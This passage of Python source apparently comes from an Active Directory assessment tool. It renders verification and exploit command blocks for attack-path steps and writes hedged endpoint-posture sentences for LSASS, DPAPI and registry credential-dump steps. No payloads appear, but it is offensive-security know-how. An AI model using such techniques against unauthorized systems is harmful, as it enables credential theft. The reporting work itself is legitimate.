            {**item, "command": str(item.get("command") or "").replace("<user>", "{auth_user}")}
            for item in template.get("verify") or []
        ],
        "exploit": list(template.get("exploit") or []),
        "references": list(template.get("references") or []),
    }
    # Per-method declarations the overlay carries (the authoring home for a
    # step finding): a declared gap and the "not exploitable by itself" flag
    # survive into the rendered block so the per-method coverage reads them.
    if template.get("gaps"):
        to_render["gaps"] = list(template["gaps"])
    if "exploitable" in template:
        to_render["exploitable"] = template["exploitable"]
    if template.get("exploit_builder") == _ACL_ABUSE_BUILDER:
        to_render["exploit"] = to_render["exploit"] + _acl_abuse_exploit_items(
            target_object_class
        )
    return render_verification(
        to_render,
        lambda text: _render_command(text, command_values),
        substitute_intro=lambda text: _render_intro(text, placeholders),
        principal_for=principal_for or _step_principal_for(command_values),
        with_methods=with_methods,
    )


def render_step_verification(step: dict[str, Any]) -> dict[str, Any]:
    """Render the structured verify / exploit / references block for one step.

    The SSOT every surface consumes (PDF report, web CTEM via the baked edge
    knowledge, the didactic card). Returns the contract shape documented in
    ``adscan_core.reporting.verification_model``, with each command filled from
    the step's own environment (DC, domain, the principal holding the right,
    template, CA, target object) and a per-command ``unfilled`` list naming the
    ``<...>`` tokens still standing: a secret (never filled) or a value the scan
    genuinely did not record. Empty lists when the relation is unknown.
    """
    empty: dict[str, Any] = {"verify": [], "exploit": [], "references": []}
    if not isinstance(step, dict):
        return empty
    relation_raw = step.get("action") or step.get("relation") or step.get("type") or ""
    entry = _localized_step_entry_for(str(relation_raw))
    if entry is None:
        return empty
    template = verification_template_for_entry(entry)
    placeholders = _extract_step_placeholders(step)
    details = step.get("details") if isinstance(step.get("details"), dict) else {}
    target_object_class = _resolve_target_object_class(
        details, placeholders.get("target", "")
    )
    rendered = _render_verification_from_template(
        template,
        placeholders,
        target_object_class=target_object_class,
        command_placeholders=_source_language_placeholders(step, placeholders),
    )
    if _is_refused_password_reset_step(str(relation_raw), details):
        # ADscan refuses this reset because a running system depends on the
        # account's password (a computer, krbtgt, a managed service account, an
        # Entra ID sync account). A deliverable must not hand the client a
        # copy-paste command for the act ADscan itself declined as disruptive;
        # the read-only verification commands stay, so the right is still
        # independently checkable.
        rendered = {**rendered, "exploit": []}
    return rendered


def _source_language_placeholders(
    step: dict[str, Any], placeholders: dict[str, str]
) -> dict[str, str]:
    """The step's placeholders in the source language, for filling commands.

    The prose fill-ins (a fallback such as ``{template}`` when the step names no
    template) follow the report language; a command that carries one must not.
    Returns ``placeholders`` itself when the render is already in the source
    language.
    """
    from adscan_core.reporting.i18n.runtime import (  # noqa: PLC0415
        active_report_language,
        report_language_scope,
    )

    if active_report_language() == SOURCE_LANGUAGE:
        return placeholders
    with report_language_scope(SOURCE_LANGUAGE):
        return _extract_step_placeholders(step)


def _is_refused_password_reset_step(relation: str, details: dict[str, Any]) -> bool:
    """True when ``relation`` is a password reset refused for its target."""
    if relation.strip().lower() not in {"forcechangepassword", "allextendedrights"}:
        return False
    from adscan_internal.services.destructive_action_policy import (  # noqa: PLC0415
        classify_destructive,
        step_target_identity,
    )

    return classify_destructive(
        relation,
        str(details.get("target_kind") or "") or None,
        target=step_target_identity(details),
    ).hard_blocked


def render_step_verify(step: dict[str, Any]) -> dict[str, str]:
    """Render the legacy two-string verify pair for one attack-path step.

    Derived from :func:`render_step_verification` (the structured SSOT), so the
    surfaces still reading ``verify_windows`` / ``verify_linux`` show the same
    commands, each preceded by its intro line and none carrying a comment.
    Either value is an empty string when nothing is authored for that platform.
    """
    rendered = render_step_verification(step)
    return {
        "windows": legacy_text_from_items(rendered["verify"], "windows"),
        "linux": legacy_text_from_items(rendered["verify"], "linux"),
    }


# ---------------------------------------------------------------------------
# LSASS-dump defensive-posture context (DumpLSASS step) — EXPOSURE VALIDATION.
#
# ADscan proves whether the credentials in LSASS were RECOVERABLE. It does NOT
# test the client's defensive stack, so a posture line NEVER attributes a
# non-completion to an endpoint-protection product. The matrix keys on
# (outcome x observed endpoint posture) and states facts, never a cause:
#   - A SUCCEEDED cell asserts the proven positive about OUR attack ("recovered
#     regardless of active endpoint protection ...").
#   - A DID_NOT_COMPLETE cell states two observed facts SIDE BY SIDE with the
#     explicit "not conclusively determined; recorded as context, not as the
#     cause" disclaimer, and uses NO causation verb (blocked/prevented/stopped/
#     detected).
#   - A POSTURE_UNKNOWN cell says NOTHING about defense (an incomplete
#     fingerprint is NOT "no endpoint protection" — the absence-trap guard).
# ``{product}`` is the client's OWN detected security product name (their
# asset, like the abused certificate-template name) — never an ADscan tool.
# One authored SSOT; both the PDF report and the web CTEM read it verbatim.
# See CLAUDE.md § "Exposure Validation, NOT Security Validation".
# ---------------------------------------------------------------------------

# Outcome half of a DID_NOT_COMPLETE cell, stated identically everywhere so the
# disclaimer phrase is one string a test can assert against.
_LSASS_DID_NOT_COMPLETE_LEAD = _prose.LSASS_DID_NOT_COMPLETE_LEAD

#: Cell to its sentences (``attack_step_prose``). SUCCEEDED x POSTURE_UNKNOWN
#: has no cell: endpoint posture was not assessed, so there is nothing honest
#: to state. The joined English form is kept for the honesty tests.
_LSASS_POSTURE_PARTS: dict[str, tuple[str, ...]] = _prose.LSASS_POSTURE_PARTS
_LSASS_POSTURE_PHRASES: dict[str, str] = {
    key: _prose.english_text(parts) for key, parts in _LSASS_POSTURE_PARTS.items()
}


def _lsass_posture_state_key(
    edr_active: bool, av_active: bool, posture_assessed: bool
) -> str:
    """Map the stamped posture booleans to a matrix posture-state key.

    ``posture_assessed`` is the absence-trap gate: when the fingerprint did not
    complete (``False``), the posture is UNKNOWN regardless of the product
    lists — an incomplete fingerprint is NOT "no endpoint protection".
    """
    if not posture_assessed:
        return "posture_unknown"
    if edr_active and av_active:
        return "edr_av_active"
    if edr_active:
        return "edr_only"
    if av_active:
        return "av_only"
    return "none_observed"


def _render_two_state_posture_context(
    step: dict[str, Any], *, outcome_field: str, phrases: dict[str, tuple[str, ...]]
) -> str:
    """Render a two-state (succeeded / attempted) posture sentence.

    The shared core of the LSASS and DPAPI renderers, which ask the SAME
    question of the SAME stamped fields and differ only in which outcome key
    they read and which authored matrix they draw from. The registry renderer
    deliberately does NOT use this: it carries an extra dimension (which
    backend produced the result, and whether the inline retry was exhausted)
    that neither of the other two has, and forcing all three through one
    signature would be an abstraction over shapes that are genuinely
    different.

    Honesty invariants, identical for every caller:
      - SUCCEEDED x POSTURE_UNKNOWN renders "": posture was not assessed, so
        there is nothing honest to state about defense.
      - A DID_NOT_COMPLETE cell never uses a causation verb and always carries
        the "not conclusively determined" lead.
      - ``posture_assessed`` false forces the UNKNOWN branch whatever the
        product lists say, because an incomplete scan is not evidence of
        absence.
      - A product-bearing cell with no product name degrades to the neutral
        wording rather than emitting a literal placeholder.

    Best-effort: returns "" on any missing or malformed field, so a step that
    was never stamped renders nothing rather than a fabricated claim.
    """
    if not isinstance(step, dict):
        return ""
    details = step.get("details") if isinstance(step.get("details"), dict) else {}
    if not isinstance(details, dict):
        return ""
    outcome_raw = str(details.get(outcome_field) or "").strip().lower()
    if outcome_raw not in ("succeeded", "attempted"):
        return ""
    posture_assessed = bool(details.get("posture_assessed"))
    edr_active = bool(details.get("edr_active"))
    av_active = bool(details.get("av_active"))
    posture_key = _lsass_posture_state_key(edr_active, av_active, posture_assessed)

    if outcome_raw == "succeeded" and posture_key == "posture_unknown":
        return ""

    parts = phrases.get(f"{outcome_raw}__{posture_key}")
    if not parts:
        return ""
    products = details.get("endpoint_products")
    names = [
        str(name).strip()
        for name in (products if isinstance(products, (list, tuple)) else [])
        if str(name).strip()
    ]
    product_display = ", ".join(names) if names else _prose.product_fallback()
    return _prose.render_parts(parts, product=product_display)


def render_lsass_posture_context(step: dict[str, Any]) -> str:
    """Render the defensive-posture context sentence for a DumpLSASS step.

    Reads the posture fields stamped onto the step's ``details`` at the LSASS
    dump seam (``lsass_dump_outcome`` / ``edr_active`` / ``av_active`` /
    ``endpoint_products`` / ``posture_assessed``), computes the matrix cell, and
    returns the authored client-safe sentence — or ``""`` when the step carries
    no posture (a posture-unblind step never emits a claim).

    Honesty invariants (locked by ``tests/unit/services/test_lsass_posture_narrative.py``):
      - SUCCEEDED × POSTURE_UNKNOWN → ``""`` (nothing to say about defense).
      - DID_NOT_COMPLETE cells never use a causation verb and always carry the
        "not conclusively determined" disclaimer.
      - ``posture_assessed`` false forces the UNKNOWN branch regardless of the
        product lists.

    Best-effort: returns ``""`` on any missing/malformed field so a step that
    was never stamped renders nothing rather than a bogus claim.
    """
    return _render_two_state_posture_context(
        step, outcome_field="lsass_dump_outcome", phrases=_LSASS_POSTURE_PARTS
    )


# ---------------------------------------------------------------------------
# DPAPI defensive-posture context (DumpDPAPI steps) — EXPOSURE VALIDATION.
#
# The same question the LSASS matrix asks, of the same stamped fields, so it
# shares that renderer's core and differs only in its prose. A DPAPI read
# recovers the master keys and the secrets they protect, which is what the
# sentences name.
#
# Partial recovery (some master keys decrypted, others still locked) is NOT a
# third outcome here. It is coverage of the dump, which the dump's own
# reporting already states, and the posture question is unchanged: if any
# material came out, the exposure is proven. Inventing a third state would add
# a vocabulary the other techniques do not have and an honesty rule nobody
# needs.
# ---------------------------------------------------------------------------

_DPAPI_DID_NOT_COMPLETE_LEAD = _prose.DPAPI_DID_NOT_COMPLETE_LEAD

_DPAPI_POSTURE_PARTS: dict[str, tuple[str, ...]] = _prose.DPAPI_POSTURE_PARTS
_DPAPI_POSTURE_PHRASES: dict[str, str] = {
    key: _prose.english_text(parts) for key, parts in _DPAPI_POSTURE_PARTS.items()
}


def render_dpapi_posture_context(step: dict[str, Any]) -> str:
    """Render the defensive-posture context sentence for a DumpDPAPI step.

    Reads the fields stamped at the DPAPI dump seam
    (``dpapi_dump_outcome`` / ``edr_active`` / ``av_active`` /
    ``endpoint_products`` / ``posture_assessed``) through the shared two-state
    core, so the honesty invariants are the LSASS renderer's, not a third copy
    of them. Returns "" for a step that carries no posture stamp.

    This existed for LSASS and for the registry reads and not for DPAPI, which
    meant a real DumpDPAPI edge in a client engagement carried no posture
    sentence while its siblings did. The data was already being stamped for the
    attempt ledger; only the authored sentence was missing.
    """
    return _render_two_state_posture_context(
        step, outcome_field="dpapi_dump_outcome", phrases=_DPAPI_POSTURE_PARTS
    )


# ---------------------------------------------------------------------------
# Registry-secrets defensive-posture context (DumpLSA / DumpSAM /
# BackupOperatorDump steps) — EXPOSURE VALIDATION. Mirrors the LSASS matrix
# above field-for-field (same honesty invariants, same absence-trap guard,
# same "recorded as context, not as the cause" framing). See
# adscan-obsidian/business/12_nomenclature_standard.md § "Interferencia
# defensiva durante un dump de credenciales" for the doctrine this
# implements: presence of a client security product is a FACT (named when
# confirmed by fingerprinting); causation of a specific non-completion is
# NEVER asserted, only offered as a correlation task for the client's own
# console.
#
# Two things this matrix adds beyond the LSASS shape, both unique to the
# registry read and both STRUCTURAL facts (never inferred):
#   - the ACCESS METHOD that produced a successful result (``source_method``
#     -- "inline", no disk artifact, vs "savekey", a hive written to disk);
#   - whether the inline method's one-shot retry was ALSO interrupted by a
#     transient pipe teardown before this result was produced
#     (``inline_retry_exhausted`` -- the exact SMB status code observed
#     twice on the SAME sensitive read, not a heuristic error-string match).
# ---------------------------------------------------------------------------

_REGISTRY_DID_NOT_COMPLETE_LEAD = _prose.REGISTRY_DID_NOT_COMPLETE_LEAD

_REGISTRY_POSTURE_PARTS: dict[str, tuple[str, ...]] = _prose.REGISTRY_POSTURE_PARTS
_REGISTRY_POSTURE_PHRASES: dict[str, str] = {
    key: _prose.english_text(parts) for key, parts in _REGISTRY_POSTURE_PARTS.items()
}

# Basis + verification for an interference that CAN be assessed: a repeated
# interruption on the sensitive read while a product's presence was
# independently confirmed by fingerprinting. Two observed facts support a
# named-confidence assessment; a host with NO confirmed product keeps the
# neutral wording, because a transient service fault produces the same broken
# pipe.
_REGISTRY_ASSESSED_INTERFERENCE_BASIS = _prose.REGISTRY_ASSESSED_INTERFERENCE_BASIS
_REGISTRY_ASSESSED_INTERFERENCE_VERIFY = _prose.REGISTRY_ASSESSED_INTERFERENCE_VERIFY

# ATTEMPTED x confirmed-active-product x repeated interruption. Replaces the
# generic attempted lead outright rather than appending to it, so the paragraph
# never argues with itself.
_REGISTRY_ATTEMPTED_ASSESSED_PARTS: dict[str, tuple[str, ...]] = (
    _prose.REGISTRY_ATTEMPTED_ASSESSED_PARTS
)
_REGISTRY_ATTEMPTED_ASSESSED_PHRASES: dict[str, str] = {
    key: _prose.english_text(parts) for key, parts in _REGISTRY_ATTEMPTED_ASSESSED_PARTS.items()
}

#: The access method behind a successful read, one sentence each.
_REGISTRY_SOURCE_METHOD_SENTENCES: dict[str, str] = _prose.REGISTRY_SOURCE_METHOD_SENTENCES
_REGISTRY_SOURCE_METHOD_CLAUSES: dict[str, str] = {
    key: " " + sentence for key, sentence in _REGISTRY_SOURCE_METHOD_SENTENCES.items()
}


def _registry_posture_state_key(
    edr_active: bool, av_active: bool, posture_assessed: bool
) -> str:
    """Map the stamped posture booleans to a matrix posture-state key.

    Identical logic to ``_lsass_posture_state_key`` — kept as a separate
    function (not shared) so the two matrices can diverge independently
    without one accidentally changing the other's behaviour.
    """
    if not posture_assessed:
        return "posture_unknown"
    if edr_active and av_active:
        return "edr_av_active"
    if edr_active:
        return "edr_only"
    if av_active:
        return "av_only"
    return "none_observed"


def render_registry_posture_context(step: dict[str, Any]) -> str:
    """Render the defensive-posture context sentence for a registry-secrets
    step (DumpLSA / DumpSAM / BackupOperatorDump).

    Reads the posture fields stamped onto the step's ``details`` at the
    registry-secrets dump seam (``registry_dump_outcome`` / ``edr_active`` /
    ``av_active`` / ``endpoint_products`` / ``posture_assessed`` /
    ``source_method`` / ``inline_retry_exhausted``), computes the matrix
    cell, and returns the authored client-safe sentence — or ``""`` when
    the step carries no posture (a posture-unblind step never emits a
    claim).

    Honesty invariants (mirrors
    ``tests/unit/services/test_lsass_posture_narrative.py``'s pattern):
      - SUCCEEDED x POSTURE_UNKNOWN -> ``""`` (nothing to say about
        defense) UNLESS ``inline_retry_exhausted`` is set, in which case the
        interference clause alone still renders (it is not a posture claim
        about the fingerprinted product — it is an observed repeated
        interruption on the SAME sensitive read, independently true of
        whether posture was fingerprinted at all).
      - DID_NOT_COMPLETE cells never use a causation verb and always carry
        the "not conclusively determined" disclaimer.
      - ``posture_assessed`` false forces the UNKNOWN branch regardless of
        the product lists.
      - A product is named ONLY when ``posture_assessed`` is True AND that
        category is active — never from the interference signal alone (the
        interference clause stays product-silent when posture was not
        fingerprinted, per the two-axes doctrine: presence is a fact only
        when independently confirmed).

    Best-effort: returns ``""`` on any missing/malformed field so a step
    that was never stamped renders nothing rather than a bogus claim.
    """
    if not isinstance(step, dict):
        return ""
    details = step.get("details") if isinstance(step.get("details"), dict) else {}
    if not isinstance(details, dict):
        return ""
    outcome_raw = str(details.get("registry_dump_outcome") or "").strip().lower()
    if outcome_raw not in ("succeeded", "attempted"):
        # Not a stamped registry-secrets step (or an unexpected token) — no claim.
        return ""
    posture_assessed = bool(details.get("posture_assessed"))
    edr_active = bool(details.get("edr_active"))
    av_active = bool(details.get("av_active"))
    inline_retry_exhausted = bool(details.get("inline_retry_exhausted"))
    source_method = str(details.get("source_method") or "").strip().lower()
    posture_key = _registry_posture_state_key(edr_active, av_active, posture_assessed)

    products = details.get("endpoint_products")
    names = [
        str(name).strip()
        for name in (products if isinstance(products, (list, tuple)) else [])
        if str(name).strip()
    ]
    product_display = ", ".join(names) if names else _prose.product_fallback()

    # A product whose presence was independently confirmed, plus a repeated
    # interruption on the sensitive read, is the one combination that
    # supports a named-confidence assessment. It gets its own coherent
    # paragraph instead of the generic lead plus an appended clause.
    product_confirmed_active = posture_assessed and (edr_active or av_active)
    if (
        outcome_raw == "attempted"
        and inline_retry_exhausted
        and product_confirmed_active
    ):
        assessed = _REGISTRY_ATTEMPTED_ASSESSED_PARTS.get(posture_key)
        if assessed:
            return _prose.render_parts(assessed, product=product_display)

    sentence = ""
    # SUCCEEDED x POSTURE_UNKNOWN: the base narrative stands alone, no
    # posture claim — same rule as LSASS.
    if not (outcome_raw == "succeeded" and posture_key == "posture_unknown"):
        cell_key = f"{outcome_raw}__{posture_key}"
        cell = _REGISTRY_POSTURE_PARTS.get(cell_key)
        if cell:
            sentence = _prose.render_parts(cell, product=product_display)

    if outcome_raw == "succeeded" and source_method in _REGISTRY_SOURCE_METHOD_SENTENCES:
        method = _prose.render_parts((_REGISTRY_SOURCE_METHOD_SENTENCES[source_method],))
        sentence = join_sentences(part for part in (sentence, method) if part)

    if inline_retry_exhausted:
        # The interference clause is INDEPENDENT of whether posture was
        # fingerprinted — it reports an observed repeated interruption on
        # the sensitive read, and names the client's product only when its
        # presence was independently confirmed (posture_assessed AND
        # active). Never attributes causation.
        # Reached with a confirmed product when the read SUCCEEDED despite the
        # interruption (the attempted case returned its own paragraph above):
        # the product interfered and the credentials came out anyway, which is
        # the most useful thing the client can learn here.
        interference = _prose.registry_interference_sentence(
            product_confirmed=product_confirmed_active, product=product_display
        )
        sentence = join_sentences(part for part in (sentence, interference) if part)

    return sentence


def resolve_technique_prose(vuln_key: str | None, *, lang: str | None = None) -> dict[str, Any]:
    """Resolve canonical technique prose for a step from ``VULN_CATALOG``.

    ``VULN_CATALOG`` is the single source of truth for *technique* prose —
    the long-form description, impact, static remediation, structured
    remediation_options, and references. An attack-step entry joins to it via
    its ``vuln_key``; this function performs that join so the per-step
    ``knowledge`` object carries the same canonical prose the finding-level
    report uses, instead of re-authoring it on the attack-step side.

    The import is lazy + best-effort: ``VULN_CATALOG`` lives in the PRO
    reporting tree and may be absent in a LITE/runtime-only context, so a
    missing module yields an empty dict and the caller falls back to the
    edge-summary already present on the catalog entry.

    Args:
        vuln_key: The catalog join key (``AttackStepCatalogEntry.vuln_key``),
            or ``None`` for an edge that does not represent a vulnerability.
        lang: Report language; default the active one. Read through the
            finding catalog's accessor, so the prose is the translated one.

    Returns:
        A dict with whichever of ``description``, ``impact``, ``remediation``,
        ``remediation_options``, ``references`` ``VULN_CATALOG`` carries for
        the key. Empty when no key, no entry, or the catalog is unavailable.
    """
    if not vuln_key:
        return {}
    try:
        from adscan_internal.pro.reporting.vuln_catalog import localized_vuln_entry
    except Exception:
        return {}
    entry = localized_vuln_entry(vuln_key, lang=lang)
    if not entry:
        return {}
    prose: dict[str, Any] = {}
    for field_name in (
        "description",
        "impact",
        "remediation",
        "remediation_options",
        "references",
    ):
        value = entry.get(field_name)
        if value:
            prose[field_name] = value
    return prose


#: Language code to its ``vuln_key`` -> verification-template index.
_VERIFICATION_BY_VULN_KEY: dict[str, dict[str, dict[str, Any]]] = {}


def _template_signature(items: list[dict[str, Any]]) -> tuple[tuple[str, str, str], ...]:
    """A comparable fingerprint of a list of command templates."""
    return tuple(
        (str(i.get("audience") or ""), str(i.get("intro") or ""), str(i.get("command") or ""))
        for i in items
    )


def _verification_index_by_vuln_key(lang: str | None = None) -> dict[str, dict[str, Any]]:
    """Build (once per language) the ``vuln_key`` -> verification-template index.

    Reads the FINAL ``ATTACK_STEP_CATALOG`` entries through
    :func:`verification_template_for_entry`, so an authored block and a block
    derived from legacy strings are indexed the same way.

    When several relations share one ``vuln_key`` they may carry DIFFERENT
    commands, because each verifies its own relation rather than the finding as
    a whole: the ten ACL relations behind ``excessive_cross_tier_rights`` each
    check a different ACE type. Serving any one of them would hand the client a
    command that returns nothing whenever their actual grant is one of the other
    nine, which invites them to dismiss a real finding as a false positive. So,
    per kind (verify / exploit) and platform, the commands are served only when
    EVERY candidate relation agrees; a disagreeing slot is omitted, which is
    honest. An object-class-aware ACL exploit is never served at finding level
    (the finding has no single target class). The rule reads only catalog
    content, never dict order, so it is stable.

    Agreement is always decided on the ENGLISH templates; a translated index
    then serves the same relation's translated items. Two relations whose
    English intros agree may be translated with different words, and that must
    never drop a command from the translated report.
    """
    from adscan_core.reporting.i18n.languages import resolve_language_code  # noqa: PLC0415
    from adscan_core.reporting.i18n.runtime import active_report_language  # noqa: PLC0415

    code = active_report_language() if lang is None else resolve_language_code(lang)
    if code in _VERIFICATION_BY_VULN_KEY:
        return _VERIFICATION_BY_VULN_KEY[code]
    candidates: dict[str, list[tuple[dict[str, Any], dict[str, Any]]]] = {}
    for entry in ATTACK_STEP_CATALOG.values():
        if not entry.vuln_key:
            continue
        template = verification_template_for_entry(entry)
        if not (template.get("verify") or template.get("exploit")):
            continue
        shown = (
            template
            if code == SOURCE_LANGUAGE
            else verification_template_for_entry(localized_step_entry(entry, code))
        )
        candidates.setdefault(entry.vuln_key, []).append((template, shown))
    index: dict[str, dict[str, Any]] = {}
    for vuln_key, pairs in candidates.items():
        merged: dict[str, Any] = {"verify": [], "exploit": [], "references": []}
        for kind in ("verify", "exploit"):
            for platform in ("windows", "linux"):
                signatures = set()
                chosen: list[dict[str, Any]] = []
                for template, shown in pairs:
                    items = [
                        i for i in template.get(kind) or [] if i.get("platform") == platform
                    ]
                    if kind == "exploit" and template.get("exploit_builder"):
                        signatures.add(("builder", template["exploit_builder"]))
                    if items:
                        # A relation with nothing for this slot does not veto
                        # the relations that agree on it.
                        signatures.add(_template_signature(items))
                        chosen = [
                            i for i in shown.get(kind) or [] if i.get("platform") == platform
                        ]
                if ("builder", _ACL_ABUSE_BUILDER) in signatures:
                    continue
                if len(signatures) == 1:
                    merged[kind].extend(chosen)
        seen_urls: set[str] = set()
        for _template, shown in pairs:
            for ref in shown.get("references") or []:
                url = str(ref.get("url") or "")
                if url and url not in seen_urls:
                    seen_urls.add(url)
                    merged["references"].append(dict(ref))
        # The per-method declarations each relation carries (a declared gap, the
        # "not exploitable by itself" flag) belong to the finding: a gap union
        # across the relations, and the flag when any relation sets it.
        seen_gaps: set[tuple[str, str]] = set()
        gaps: list[dict[str, Any]] = []
        for _template, shown in pairs:
            # Serve the shown language's gap (its translated ``reason``); the
            # English ``_template`` and ``shown`` carry the same method/kind, so
            # the union is identical and in the source language shown IS template.
            for gap in shown.get("gaps") or []:
                signature = (gap.get("method", ""), gap.get("kind", ""))
                if signature not in seen_gaps:
                    seen_gaps.add(signature)
                    gaps.append(dict(gap))
            if "exploitable" in template and "exploitable" not in merged:
                merged["exploitable"] = template["exploitable"]
        if gaps:
            merged["gaps"] = gaps
        if merged["verify"] or merged["exploit"] or merged.get("gaps"):
            index[vuln_key] = merged
    _VERIFICATION_BY_VULN_KEY[code] = index
    return index


def _finding_placeholders(values: dict[str, str] | None) -> dict[str, str]:
    """Placeholder values for a FINDING (no step): real values, else fill-ins."""
    supplied = {
        k: v for k, v in (values or {}).items() if isinstance(v, str) and v.strip()
    }
    placeholders: dict[str, str] = {}
    for key, default in _extract_step_placeholders({}).items():
        if key in supplied:
            placeholders[key] = supplied[key].strip()
        elif key in _COMMAND_BLOCK_PLACEHOLDER_KEYS or default.startswith("<"):
            placeholders[key] = default
        else:
            placeholders[key] = _FINDING_FILL_INS.get(key, "<" + key + ">")
    return placeholders


#: Readable fill-ins for the finding-level placeholders a finding may not pin:
#: the account that holds the abused right is what an exploit command runs as.
_FINDING_FILL_INS: dict[str, str] = {
    "executing_principal": "<account_holding_the_right>",
    "source_identity": "<account_holding_the_right>",
}


def resolve_technique_verification(
    vuln_key: str | None,
    values: dict[str, str] | None = None,
    *,
    principal_for: Any = None,
    with_methods: bool = False,
) -> dict[str, Any]:
    """Resolve the structured verification block for a FINDING from the step catalog.

    Inverse of :func:`resolve_technique_prose` (``vuln_key`` -> step entries).
    The finding-level fallback when ``VULN_CATALOG`` carries no block of its
    own. The step templates carry ``{placeholder}`` tokens; a finding has no
    step, so each token is filled from ``values`` (real finding data: ``domain``,
    ``dc_ip``, ``template``, ``target_identity`` ...) and otherwise becomes an
    obvious ``<token>`` fill-in. A raw ``{token}`` never reaches the client.

    Returns:
        The contract-shape block, or an empty block when the step catalog has
        nothing for the key.
    """
    empty: dict[str, Any] = {"verify": [], "exploit": [], "references": []}
    if not vuln_key:
        return empty
    template = _verification_index_by_vuln_key().get(vuln_key)
    if not template:
        return empty
    placeholders = _finding_placeholders(values)
    return _render_verification_from_template(
        template,
        placeholders,
        target_object_class="",
        principal_for=principal_for,
        with_methods=with_methods,
    )


def resolve_technique_verify(
    vuln_key: str | None, values: dict[str, str] | None = None
) -> dict[str, str]:
    """Legacy two-string verify pair for a FINDING, derived from the structured block.

    Returns:
        ``{"verify_windows": ..., "verify_linux": ...}``, or ``{}`` when the
        step catalog has no verify commands for the key.
    """
    block = resolve_technique_verification(vuln_key, values)
    if not block["verify"]:
        return {}
    return {
        "verify_windows": legacy_text_from_items(block["verify"], "windows"),
        "verify_linux": legacy_text_from_items(block["verify"], "linux"),
    }


def build_step_knowledge(step: dict[str, Any]) -> dict[str, Any] | None:
    """Build the rich ``knowledge`` sub-object for one attack-path step.

    Resolves the step's relation to its catalog entry and bundles the
    human-facing knowledge so it travels into ``attack_paths_snapshot.json``
    for the web (Phase 2) and report (Phase 3). The narrative and remediation
    steps are RENDERED against the step's own details (source/target/template)
    so they are concrete, not templated.

    Technique prose (the long-form ``description``, ``impact``, static
    ``remediation``, structured ``remediation_options``, ``references``) is
    pulled from ``VULN_CATALOG`` via the ``vuln_key`` join — that catalog is
    the single source of truth for technique prose, so it is not duplicated on
    the attack-step side. Only the genuinely edge-specific bits are authored
    here: the rendered ``narrative``, the rendered (templated) per-edge
    ``remediation_steps``, the MITRE technique mapping, the concise
    ``step_summary`` edge label, and the ``vuln_key`` join itself.

    When no ``vuln_key`` resolves (an edge with no matching finding, or a
    LITE context without the PRO catalog), the canonical ``description`` falls
    back to the edge summary so the shape never loses its description.

    The emitted shape (self-describing — Phase 2/3 depend on it):
        {
            "description": str,                 # canonical technique prose (VULN_CATALOG)
            "impact": str,                      # from VULN_CATALOG (omitted if absent)
            "remediation": list[str],           # static, from VULN_CATALOG (omitted if absent)
            "remediation_options": list[dict],  # structured, from VULN_CATALOG (omitted if absent)
            "references": list[str],            # from VULN_CATALOG (omitted if absent)
            "step_summary": str,                # concise edge-specific summary label
            "remediation_steps": list[str],     # rendered, ordered, edge-specific
            "narrative": str,                   # rendered long-form sentence
            "verify_windows": str,              # native MS check (omitted if absent)
            "verify_linux": str,                # tool/reference check (omitted if absent)
            "mitre_technique_id": str | None,
            "mitre_technique_name": str | None,
            "vuln_key": str | None,             # the unification join to a finding
        }

    Args:
        step: Raw attack-path step dict with at least ``action``/``relation``
            and an optional ``details`` dict.

    Returns:
        The knowledge dict, or ``None`` when the relation has no catalog entry.
    """
    if not isinstance(step, dict):
        return None
    relation_raw = step.get("action") or step.get("relation") or step.get("type") or ""
    entry = _localized_step_entry_for(str(relation_raw))
    if entry is None:
        return None
    narrative = render_step_narrative(step) or (entry.narrative_template or "")
    # What the step yields depends on its target for some relations (local
    # administrator on a member computer, a compromise on a writable domain
    # controller or a group): the one-line summary says which.
    edge_summary = arrival_step_summary(
        str(relation_raw), step.get("details") if isinstance(step.get("details"), dict) else None
    ) or (entry.description or "")
    prose = resolve_technique_prose(entry.vuln_key)
    knowledge: dict[str, Any] = {
        # Canonical technique prose from VULN_CATALOG; falls back to the edge
        # summary when no vuln_key resolves so the field is never empty.
        "description": prose.get("description") or edge_summary,
        "step_summary": edge_summary,
        "remediation_steps": render_step_remediation(step),
        "narrative": narrative,
        "mitre_technique_id": entry.mitre_technique_id,
        "mitre_technique_name": entry.mitre_technique_name,
        "vuln_key": entry.vuln_key,
    }
    # Independent-verification block (client reproduces the finding by hand).
    # Rendered against the step; omitted when not authored so the shape is clean.
    # ``verification`` is the structured SSOT (verify / exploit / references);
    # the two legacy strings are derived from it for surfaces not migrated yet.
    _verification = render_step_verification(step)
    if _verification["verify"] or _verification["exploit"]:
        knowledge["verification"] = _verification
    _verify_win = legacy_text_from_items(_verification["verify"], "windows")
    _verify_lin = legacy_text_from_items(_verification["verify"], "linux")
    if _verify_win:
        knowledge["verify_windows"] = _verify_win
    if _verify_lin:
        knowledge["verify_linux"] = _verify_lin
    # Defensive-posture context for a DumpLSASS step (endpoint posture observed
    # at dump time). Omitted when empty — a non-LSASS step, or an LSASS step with
    # no stamped posture, carries no claim. Exposure-Validation honesty is baked
    # into the authored matrix, not this call site.
    _posture_context = render_lsass_posture_context(step)
    if _posture_context:
        knowledge["defensive_posture_context"] = _posture_context
    # Surface the remaining canonical prose fields when VULN_CATALOG carries
    # them — absent fields are omitted so the shape stays clean.
    for field_name in ("impact", "remediation", "remediation_options", "references"):
        value = prose.get(field_name)
        if value:
            knowledge[field_name] = value
    if knowledge.get("remediation_options"):
        # The finding catalog conditions some runbook items on the variant of
        # the weakness (classic constrained delegation today). Resolve them for
        # THIS step at the same seam the finding resolves them, or the step
        # card carries the authoring markers and every alternative wording.
        from adscan_core.reporting.constrained_delegation import (  # noqa: PLC0415
            filter_options_for_step_details,
        )

        knowledge["remediation_options"] = filter_options_for_step_details(
            knowledge["remediation_options"], step.get("details")
        )
    return knowledge


#: The closing sentence of a path summary per status, and per position of a
#: safety abstention (``attack_step_prose``). A ``blocked`` path is one ADscan
#: withheld from live execution for safety; never "a control stopped it".
_STATUS_SENTENCE: dict[str, str] = _prose.PATH_STATUS_SENTENCES
_SAFETY_ABSTENTION_POSITION_SENTENCE: dict[str, str] = _prose.PATH_SAFETY_POSITION_SENTENCES

#: The status phrase inside "This attack path ...", kept for the doctrine tests.
_STATUS_PHRASE: dict[str, str] = {
    key: sentence.removeprefix("This attack path ").removesuffix(".")
    for key, sentence in _STATUS_SENTENCE.items()
}
_SAFETY_ABSTENTION_POSITION_PHRASE: dict[str, str] = {
    key: sentence.removeprefix("This attack path ").removesuffix(".")
    for key, sentence in _SAFETY_ABSTENTION_POSITION_SENTENCE.items()
}


@_declares_node_identities(records="path")
